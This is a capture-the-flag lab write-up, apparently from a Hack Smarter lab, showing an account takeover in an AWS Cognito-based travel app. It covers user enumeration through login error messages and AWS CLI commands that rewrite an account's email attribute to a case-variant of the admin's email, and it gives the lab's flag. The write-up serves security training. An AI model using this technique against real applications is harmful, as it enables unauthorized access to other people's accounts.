---
title: 'Incognito Travel'
date: '2026-12-07'
excerpt: 'Easy - AWS'
prog: 'Hack Smarter Labs - December 2026'
type: 'labs'
---

<div class="writeup-header">
<div class="writeup-header-text">
<div class="writeup-org">Hack Smarter</div>
<h1 class="writeup-title">Incognito Travel</h1>
<div class="writeup-date">December 2026 &middot; Labs</div>
</div>
</div>
<p class="lead mb-4"><b>Objective</b><br />
Incognito Travel is rolling out a new authentication process for their flagship travel application. Before deploying to production, they have contracted Hack Smarter to rigorously test the new authentication flow. The target application leverages Amazon Cognito to handle its identity and access management.
<br />
Can you take over the admin's account?
<br /><br />
<b>Initial Access</b><br />
The client has provided you with the URL but no other information for intitial access.
</p>


<h4 class="mb-3">Tasks</h4>
<p class="mb-2"><strong>Question 1:</strong> What is the flag? (you need to take over the admin's account)</p>
<p class="mb-3">The URL shows us the following page.</p>

![Incognitotravel1](/images/incognitotravel_hacksmarter_image1.png)

<p class="mb-3">Clicking on the <b>About</b> page shows us the following. Notice the email <code>cory@hacksmarter.hsm</code>.</p>

![Incognitotravel2](/images/incognitotravel_hacksmarter_image2.png)

<p class="mb-3">When we visit the <b>Login</b> page, we notice that it is preset with another email address: <code>agent@hacksmarter.hsm</code>.</p>

![Incognitotravel3](/images/incognitotravel_hacksmarter_image3.png)

<p class="mb-3">Attempting to login with <code>agent@hacksmarter.hsm</code> and any password returns the error 'User does not exist'.</p>

![Incognitotravel4](/images/incognitotravel_hacksmarter_image4.png)

<p class="mb-3">If we attempt to login with <code>cory@hacksmarter.hsm</code> and use any password, we see the error 'Incorrect password'.</p>

![Incognitotravel5](/images/incognitotravel_hacksmarter_image5.png)

<p class="mb-3">Now we can infer which Agent Identifier (Email) exists and which does not. Inspecting the client-side source code reveals the following JavaScript.</p>

```JavaScript
<script>
    const COGNITO_CONFIG = { userPoolId: 'us-east-1_oD3UFpsYO', clientId: '2rul3l51hn06s55m18k7e5st8d' };
    const API_URL = 'https://2xit2qxbnf.execute-api.us-east-1.amazonaws.com'; 
    let isLogin = true;

    function openModal() { document.getElementById('login-modal').style.display = 'flex'; }
    function closeModal() { document.getElementById('login-modal').style.display = 'none'; }
    function logout() { localStorage.clear(); location.reload(); }

    function toggleAuth() {
        isLogin = !isLogin;
        document.getElementById('modal-title').innerText = isLogin ? 'Authenticate' : 'Request Access';
        document.getElementById('action-btn').innerText = isLogin ? 'Login' : 'Submit Request';
        document.getElementById('toggle-link').innerText = isLogin ? 'Request Access' : 'Return to Authentication';
        document.getElementById('message').innerText = '';
    }

    async function handleAuth() {
        const email = document.getElementById('email').value;
        const password = document.getElementById('password').value;
        const msg = document.getElementById('message');
        if (isLogin) {
            try {
                const res = await fetch(`${API_URL}/login`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email, password }) });
                const data = await res.json();
                if (res.ok && data.tokens) {
                    localStorage.setItem('id_token', data.tokens.id_token);
                    localStorage.setItem('token', data.tokens.access_token);
                    msg.style.color = 'var(--success)'; msg.innerText = "Access Granted.";
                    setTimeout(() => { closeModal(); loadProfile(data.tokens.id_token); }, 1000);
                } else { msg.innerText = data.message; }
            } catch (e) { msg.innerText = "Offline."; }
        } else {
            try {
                const res = await fetch(`${API_URL}/register`, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ email, password }) });
                const data = await res.json();
                if (res.ok) { msg.style.color = 'var(--success)'; msg.innerText = data.message; setTimeout(() => toggleAuth(), 2000); }
                else { msg.innerText = data.message; }
            } catch (e) { msg.innerText = "Error."; }
        }
    }

    async function loadProfile(token) {
        try {
            const res = await fetch(`${API_URL}/profile`, { headers: { 'Authorization': `Bearer ${token}` } });
            const data = await res.json();
            if (data.profile) {
                document.getElementById('landing-page').style.display = 'none';
                document.getElementById('dashboard-panel').style.display = 'block';
                document.getElementById('nav-login-btn').style.display = 'none';
                document.getElementById('user-greeting').style.display = 'inline';
                document.getElementById('user-greeting').innerText = `Agent: ${data.profile.name}`;
                document.getElementById('logout-link').style.display = 'inline';
                document.getElementById('profile-name').innerText = data.profile.name;
                document.getElementById('update-name').value = data.profile.name;
                document.getElementById('update-email').value = data.profile.email;
                if (data.profile.flag) { document.getElementById('flag-container').style.display = 'block'; document.getElementById('flag-value').innerText = data.profile.flag; }
                const tripsList = document.getElementById('trips-list');
                if (data.profile.trips.length > 0) {
                    tripsList.innerHTML = data.profile.trips.map(t => `<div class="trip-item"><strong>${t}</strong></div>`).join('');
                } else { tripsList.innerHTML = "<p>No active missions.</p>"; }
            }
        } catch (e) { console.error(e); }
    }

    async function updateProfile() {
        const token = localStorage.getItem('id_token');
        const name = document.getElementById('update-name').value;
        const msg = document.getElementById('dashboard-msg');
        try {
            const res = await fetch(`${API_URL}/update-profile`, { method: 'POST', headers: { 'Content-Type': 'application/json', 'Authorization': `Bearer ${token}` }, body: JSON.stringify({ name }) });
            const data = await res.json();
            msg.style.color = res.ok ? 'var(--success)' : 'var(--danger)'; msg.innerText = data.message;
        } catch (e) { msg.innerText = "Failed."; }
    }

    window.onload = () => { const token = localStorage.getItem('id_token'); if (token) loadProfile(token); };
</script>
```

<p class="mb-3">Notice that <code>COGNITO_CONFIG</code> contains the <code>userPoolId</code> and <code>clientId</code>.</p> 
<p class="mb-3">We can conclude that AWS Cognito is being used. It is a service that handles user login, permissions, and user management for apps. It has two main parts: User Pools and Identity Pools. User Pools allows users to create accounts and log in. Once users are logged in, they obtain an access token that allows them to use AWS tools to view and modify their account information.</p>
<p class="mb-3">AWS Cognito can be misconfigured to allow an account takeover if the app uses the email attribute to identify users. This vulnerabiltiy exists due to two main issues:</p>
<ul>
    <li>Writable Attribute(s): By default, AWS Cognito allows authenticated users to modify their own attributes (including email) using the access token via the AWS API.</li>
    <li>Improper User Identification: Applications using the email attribute instead of the sub (subject) claim to identify users. According to the OpenID Connect specification, only the sub claim is guaranteed to be unique and should be used for user identification.</li>
</ul>
<p class="mb-3">Earlier during the login page, we can also request access. We register the login credentials <code>agent@hacksmarter.hsm</code>:<code>Password123</code> and then we are able to log in. Once we are logged in, we can see a Guest user dashboard. Inspecting the webpage and DevTools reveals that there is a token located under Local Storage.</p>

![Incognitotravel6](/images/incognitotravel_hacksmarter_image6.png)

<p class="mb-3">Our plan now is to first save the <code>TOKEN</code> in a variable in our terminal to use it for querying the <code>cognito-idp</code> using AWS CLI.</p>

```console
user@debian:~$ export TOKEN=eyJ...Tqg
```

<p class="mb-3">Then we retrieve the user's information from AWS Cognito.</p>

```console
user@debian:~$ aws cognito-idp get-user --region us-east-1 --access-token $TOKEN
{
    "Username": "e42864b8-c0e1-7098-213d-ac441ae88be1",
    "UserAttributes": [
        {
            "Name": "email",
            "Value": "agent@hacksmarter.hsm"
        },
        {
            "Name": "sub",
            "Value": "e42864b8-c0e1-7098-213d-ac441ae88be1"
        }
    ]
}
```

<p class="mb-3">Now we can update our <code>agent@hacksmarter.hsm</code> email to a case-variant of Cory's email (<code>Cory@hacksmarter.hsm</code>).</p>

```console
user@debian:~$ aws cognito-idp update-user-attributes \
    --region us-east-1 \
    --access-token $TOKEN \
    --user-attributes Name=email,Value=Cory@hacksmarter.hsm
{
    "CodeDeliveryDetailsList": [
        {
            "Destination": "C***@h***",
            "DeliveryMedium": "EMAIL",
            "AttributeName": "email"
        }
    ]
}
```

<p class="mb-3">We verify the change and notice that our login email has been successfully changed. Note that the password we set earlier is still the same.</p>

```console
user@debian:~$ aws cognito-idp get-user --region us-east-1 --access-token $TOKEN
{
    "Username": "e42864b8-c0e1-7098-213d-ac441ae88be1",
    "UserAttributes": [
        {
            "Name": "email",
            "Value": "Cory@hacksmarter.hsm"
        },
        {
            "Name": "sub",
            "Value": "e42864b8-c0e1-7098-213d-ac441ae88be1"
        }
    ]
}
```

<p class="mb-3">Logging in with the credentials <code>Cory@hacksmarter.hsm</code>:<code>Password123</code> is successful and gives us the flag needed on the dashboard.</p>

![Incognitotravel7](/images/incognitotravel_hacksmarter_image7.png)

<p class="mb-5"><strong>Answer:</strong> HSM{C0gnit0_Em4il_N0rmaliz4ti0n_FTW}</p>
<br />


<hr />
<section class="text-center" style="margin-top:1.5rem; margin-bottom:1.5rem;">
<p class="mb-1" style="font-style:italic; font-size:1.125rem;">See you in the next Hacking Lab.</p>
<p class="mb-0" style="font-weight:700;">@aaronamran</p>
<p class="text-muted small mt-1">December 2026</p>
</section>

<div class="writeup-nav">
</div>
</div>